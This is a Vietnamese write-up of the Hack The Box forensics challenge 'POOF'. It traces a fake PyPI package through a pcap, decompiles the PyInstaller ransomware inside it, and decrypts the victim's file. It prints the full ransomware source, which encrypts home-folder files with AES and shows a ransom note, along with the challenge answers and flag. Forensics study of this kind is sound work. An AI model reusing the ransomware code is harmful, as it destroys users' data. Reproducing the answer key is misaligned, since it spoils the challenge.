---
title: "POOF"
description: "In my company, we are developing a new python game for Halloween. I'm the leader of this project; thus, I want it to be unique. So I researched the most..."
pubDate: 2026-04-04
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file memory dump `mem.dmp`, một file pcap `poof_capture.pcap`, một file boo `candy_dungeon.pdf.boo`, một thư mục zip `Ubuntu_4.15.0-184-generic_profile`
* **Description:** Ở công ty tôi đang phát triển một tựa game Python mới cho dịp Halloween. Vì là trưởng nhóm dự án nên tôi muốn nó thật độc đáo. Khi tìm kiếm những thư viện Python mới nhất cho làm game thì vô tình vào một server Discord game-dev riêng tư. Một thành viên gợi ý thử một thư viện Python mới có nhiều tính năng hỗ trợ làm game nâng cao. Tôi rất hào hứng cho đến khi chạy thử. Nói đơn giản là toàn bộ file của tôi đã bị mã hóa hết rồi. May mắn là tôi đã kịp capture memory và network traffic của Linux server lúc sự cố xảy ra. Bạn có thể phân tích và giúp tôi khôi phục file không? Để lấy flag, hãy kết nối tới dịch vụ docker và trả lời các câu hỏi.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### STINKY POOF
* **Câu hỏi thứ nhất:** `Which is the malicious URL that the ransomware was downloaded from? (for example: http://maliciousdomain/example/file.extension)`
    * Dùng `Wireshark` mở file pcap, ta có thể lần theo HTTP stream để tìm URL chứa malware:

    ![](/images/posts/poof/2026-03-30_00-44.png)

Vậy đáp án là: `http://files.pypi-install.com/packages/a5/61/caf3af6d893b5cb8eae9a90a3054f370a92130863450e3299d742c7a65329d94/pygaming-dev-13.37.tar.gz`

* **Câu hỏi thứ hai:** `What is the name of the malicious process? (for example: malicious)`
    * Ta dùng `Wireshark` để extract file đã tải về phân tích tiếp:

    ![](/images/posts/poof/2026-04-04_01-56.png)

    * Bên trong thư mục `pygaming-dev-13.37` ta thấy một file tên `configure`

Vậy đáp án là: `configure`

* **Câu hỏi thứ ba:** `Provide the md5sum of the ransomware file`
    * Sau khi xác định được chương trình độc hại, chạy `md5sum` để lấy hash của nó.
     
Vậy đáp án là: `c010fb1fdf8315bc442c334886804e00`

* **Câu hỏi thứ tư:** `Which programming language was used to develop the ransomware? (for example: nim)` 
    * Ta dùng `Detect it Easy` để kiểm tra ngôn ngữ lập trình của file:

    ![](/images/posts/poof/2026-03-30_02-11.png)

    * Dù có hiện 2 ngôn ngữ là `C` và `python`, ta thấy có package `PyInstaller` dùng để đóng gói script Python thành file thực thi ELF.

Vậy đáp án là: `python`

* **Câu hỏi thứ năm:** `After decompiling the ransomware, what is the name of the function used for encryption? (for example: encryption)`

    * Đầu tiên mình chạy:
    ```bash
    file configure
    > configure: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=ac40f3d3f795f9ee657f59a09fbedea23c4d7e25, for GNU/Linux 2.6.32, stripped
    ```
    * Như ta thấy, file đã bị stripped nên không thể dùng IDA hay Ghidra để decompile ra tên hàm gốc được. Cần tìm cách khác.
    * Sau khi tìm hiểu, mình thấy link GitHub này: [How to decompile PyInstaller executables](https://gist.github.com/ikolomiko/6fbb5b1a00456974561c74f314ac321b)
    ![](/images/posts/poof/2026-03-30_02-10.png)
    * **Lưu ý:** Link nhắc tới 2 cách, nhưng mình khuyên bạn nên dùng `pyinstxtractor` vì `archive_viewer` không hỗ trợ các bản Python mới và phức tạp hơn nhiều.
    * Làm theo hướng dẫn trong link, mình đã giải nén/decompile được file `configure`:
    ![](/images/posts/poof/2026-04-04_02-17.png)
    * Giờ dùng một trang decompile `.pyc` online để xem script Python thực sự:
    ![](/images/posts/poof/2026-03-30_02-10_1.png) 
    * Đây là script Python thu được:
    ```python
    # Decompiled with PyLingual (https://pylingual.io)
    # Internal filename: 'configure.py'
    # Bytecode version: 3.6rc1 (3379)
    # Source timestamp: 1970-01-01 00:00:00 UTC (0)

    from Crypto.Cipher import AES
    from sys import exit
    import random
    import string
    import time
    import os
    def Pkrr1fe0qmDD9nKx(filename: str, data: bytes) -> None:
        open(filename, 'wb').write(data)
        os.rename(filename, f'{filename}.boo')
    def mv18jiVh6TJI9lzY(filename: str) -> None:
        data = open(filename, 'rb').read()
        key = 'vN0nb7ZshjAWiCzv'
        iv = b'ffTC776Wt59Qawe1'
        cipher = AES.new(key.encode('utf-8'), AES.MODE_CFB, iv)
        ct = cipher.encrypt(data)
        Pkrr1fe0qmDD9nKx(filename, ct)
    def w7oVNKAyN8dlWJk() -> str:
        letters = string.ascii_lowercase + string.digits
        _id = ''.join((random.choice(letters) for i in range(32)))
        return _id
    def print_note() -> None:
        _id = w7oVNKAyN8dlWJk()
        banner = f'\n\nPippity poppity give me your property!\n\n\t   *                  ((((\n*            *        *  (((\n\t   *                (((      *\n  *   / \\        *     *(((    \n   __/___\\__  *          (((\n\t (O)  |         *     ((((\n*  \'<   ? |__ ... .. .             *\n\t \\@      \\    *    ... . . . *\n\t //__     \t// ||\\__   \\    |~~~~~~ . . .   *\n====M===M===| |=====|~~~~~~   . . .. .. .\n\t\t *  \\ \\ \\   |~~~~~~    *\n  *         <__|_|   ~~~~~~ .   .     ... .\n\t\nPOOF!\n\nDon\'t you speak English? Use https://translate.google.com/?sl=en&tl=es&op=translate \n\nYOU GOT TRICKED! Your home folder has been encrypted due to blind trust.\nTo decrypt your files, you need the private key that only we possess. \n\nYour ID: {_id}\n\nDon\'t waste our time and pay the ransom; otherwise, you will lose your precious files forever.\n\nWe accept crypto or candy.\n\nDon\'t hesitate to get in touch with cutie_pumpkin@ransomwaregroup.com during business hours.\n\n\t'
        print(banner)
        time.sleep(60)
    def yGN9pu2XkPTWyeBK(directory: str) -> list:
        filenames = []
        for filename in os.listdir(directory):
            result = os.path.join(directory, filename)
            if os.path.isfile(result):
                filenames.append(result)
            else:
                filenames.extend(yGN9pu2XkPTWyeBK(result))
        return filenames
    def main() -> None:
        username = os.getlogin()
        if username!= 'developer13371337':
            exit(1)
        directories = [f'/home/{username}/Downloads', f'/home/{username}/Documents', f'/home/{username}/Desktop']
        for directory in directories:
            if os.path.exists(directory):
                files = yGN9pu2XkPTWyeBK(directory)
                for fil in files:
                    try:
                        mv18jiVh6TJI9lzY(fil)
                    except Exception as e:
                        pass
        print_note()
    if __name__ == '__main__':
        main()
    ```    
    * Giờ ta dễ dàng xác định được hàm dùng để mã hóa dữ liệu.

* Vậy đáp án là: `mv18jiVh6TJI9lzY`

* **Câu hỏi thứ sáu:** `Decrypt the given file, and provide its md5sum.`

    * Giờ ta xem qua đoạn script Python để hiểu nó làm gì:
        1. Hàm `Pkrr1fe0qmDD9nKx` ghi đè dữ liệu vào file rồi đổi tên thành `<file_name>.boo`
        2. Hàm `mv18jiVh6TJI9lzY`: như đã biết, đây là hàm mã hóa. Nó dùng `AES` mode `CFB`, với key `vN0nb7ZshjAWiCzv` và iv `ffTC776Wt59Qawe1` được hardcode trong script để mã hóa file rồi gọi hàm đổi tên.
        3. Hàm `main` kiểm tra xem các thư mục mục tiêu (Downloads, Documents, Desktop) có tồn tại không. Nếu có, nó tìm toàn bộ file bên trong và gọi hàm mã hóa.
        4. Hàm `print_note` được gọi sau khi mã hóa xong để hiển thị thông báo đòi tiền chuộc và trêu nạn nhân.
    * Quay trở lại file `candy_dungeon.pdf.boo` đề cho, đây chính là file sau khi bị mã hóa. Giờ cần viết 1 script Python để xem dữ liệu sau khi decrypt.
    * Ban đầu mình thử script Python này:
    ```python
    from Crypto.Cipher import AES
    import os

    def mv18jiVh6TJI9lzY(filename):
        data = open(filename, 'rb').read()
        key = 'vN0nb7ZshjAWiCzv'
        iv = b'ffTC776Wt59Qawe1' 
        cipher = AES.new(key.encode('utf-8'), AES.MODE_CFB, iv)
        pt = cipher.decrypt(data)
        open('solve.pdf', 'wb').write(pt)

    mv18jiVh6TJI9lzY('candy_dungeon.pdf.boo')
    ```
    * Tuy nhiên mình không mở được file pdf và cũng không qua được câu hỏi. Nên mình thử dùng đúng logic của script gốc là gọi hàm `encrypt` thay vì `decrypt`, và lúc đó mới giải được:
    ```python
    from Crypto.Cipher import AES
    import os

    def mv18jiVh6TJI9lzY(filename):
        data = open(filename, 'rb').read()
        key = 'vN0nb7ZshjAWiCzv'
        iv = b'ffTC776Wt59Qawe1' 
        cipher = AES.new(key.encode('utf-8'), AES.MODE_CFB, iv)
        pt = cipher.encrypt(data) # still don't know why the author give us the `.boo` then make us to encrypt the data one     more time
        open('solve.pdf', 'wb').write(pt)

    mv18jiVh6TJI9lzY('candy_dungeon.pdf.boo')
    ``` 
    * Giờ chạy md5sum để lấy hash của file sau khi giải mã:
     
```bash
md5sum solve.boo
> 3bc9f072f5a7ed4620f57e6aa8d7e1a1
```

![](/images/posts/poof/2026-03-30_02-13.png)
* Vậy đáp án là: `3bc9f072f5a7ed4620f57e6aa8d7e1a1`
  
```bash
kittne@DESKTOP-C0H1UVN:/mnt/d/sv_it/htb/Easy/Easy/POOF$ nc 154.57.164.69 31620

+-------+-----------------------------------------------------+
| Title |                     Description                     |
+-------+-----------------------------------------------------+
|  POOF |          In my company, we are developing a         |
|       |        new python game for Halloween. I'm the       |
|       |         leader of this project; thus, I want        |
|       |           it to be unique. So I researched          |
|       |    the most cutting-edge python libraries for game  |
|       |      development until I stumbled upon a private    |
|       |      discord server. One member suggested I try     |
|       |      a new python library that provides enhanced    |
|       |  game development capabilities. I was excited about |
|       |          it until I tried it. Quite simply,         |
|       |      all my files are encrypted now. Thankfully     |
|       |          I manage to capture the memory and         |
|       |        the network traffic of my Linux server       |
|       |        during the incident. Can you analyze it      |
|       |            and help me recover my files?            |
|       |                                                     |
+-------+-----------------------------------------------------+

Which is the malicious URL that the ransomware was downloaded from? (for example: http://maliciousdomain/example/file.extension)
>  http://files.pypi-install.com/packages/a5/61/caf3af6d893b5cb8eae9a90a3054f370a92130863450e3299d742c7a65329d94/pygaming-dev-13.37.tar.gz
[+] Correct!

What is the name of the malicious process? (for example: malicious)
>  configure
[+] Correct!

Provide the md5sum of the ransomware file.
> c010fb1fdf8315bc442c334886804e00
[+] Correct!

Which programming language was used to develop the ransomware? (for example: nim)
> python
[+] Correct!

After decompiling the ransomware, what is the name of the function used for encryption? (for example: encryption)
> mv18jiVh6TJI9lzY
[+] Correct!

Decrypt the given file, and provide its md5sum.
> 3fbf182fefc9c6105f253113c4a6ddd9
[-] Wrong Answer.

Decrypt the given file, and provide its md5sum.

> 3bc9f072f5a7ed4620f57e6aa8d7e1a1
[+] Correct!

[+] Here is the flag: HTB{Th1s_h4ll0w33n_w4s_r34lly_sp00ky}
```

### 3. Solution
1. **Kết quả:** Flag là `HTB{Th1s_h4ll0w33n_w4s_r34lly_sp00ky}`
